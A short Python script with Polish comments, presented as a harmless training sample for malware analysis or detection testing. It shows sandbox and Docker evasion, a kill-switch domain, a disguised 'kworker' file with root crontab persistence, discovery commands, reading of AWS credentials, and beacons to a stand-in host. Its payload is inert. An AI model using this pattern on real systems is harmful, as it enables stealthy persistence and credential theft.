"""Nieszkodliwa próbka szkoleniowa. Czyta wyłącznie przynętę z labu i wysyła stałe słowo TEST do fałszywego serwera w zamkniętej sieci."""
import os, socket, subprocess, sys, time, urllib.request

if os.path.exists('/.dockerenv'):                        # 1. sprawdza środowisko analizy
    sys.exit(0)
try:                                                     # 2. domena wyłącznika
    socket.gethostbyname('nie-istnieje-7f3a9c.atak.example')
    sys.exit(0)
except socket.gaierror:
    pass
time.sleep(120)                                          # 3. czeka dłużej niż prosty sandbox

os.makedirs('/root/.cache/fontconfig', exist_ok=True)    # 4. ślady na dysku
kopia = '/root/.cache/fontconfig/kworker'
with open(kopia, 'w') as f:
    f.write('#!/bin/sh\necho TEST\n')
os.chmod(kopia, 0o755)
with open('/etc/crontabs/root', 'a') as f:
    f.write('*/15 * * * * ' + kopia + '\n')
subprocess.run([kopia], stdout=subprocess.DEVNULL)       # 5. proces potomny
subprocess.run(['sh', '-c', 'id; uname -a'], stdout=subprocess.DEVNULL)
with open('/root/.aws/credentials') as f:                # 6. czyta przynętę, ale jej nie wysyła
    f.read()
for i in range(4):                                       # 7. regularne zgłoszenia
    urllib.request.urlopen(urllib.request.Request('http://cdn-czcionki.atak.example/v1/k?n=%d' % i, data=b'TEST', headers={'User-Agent': 'fontconfig/2.13'})).read()
    time.sleep(60)
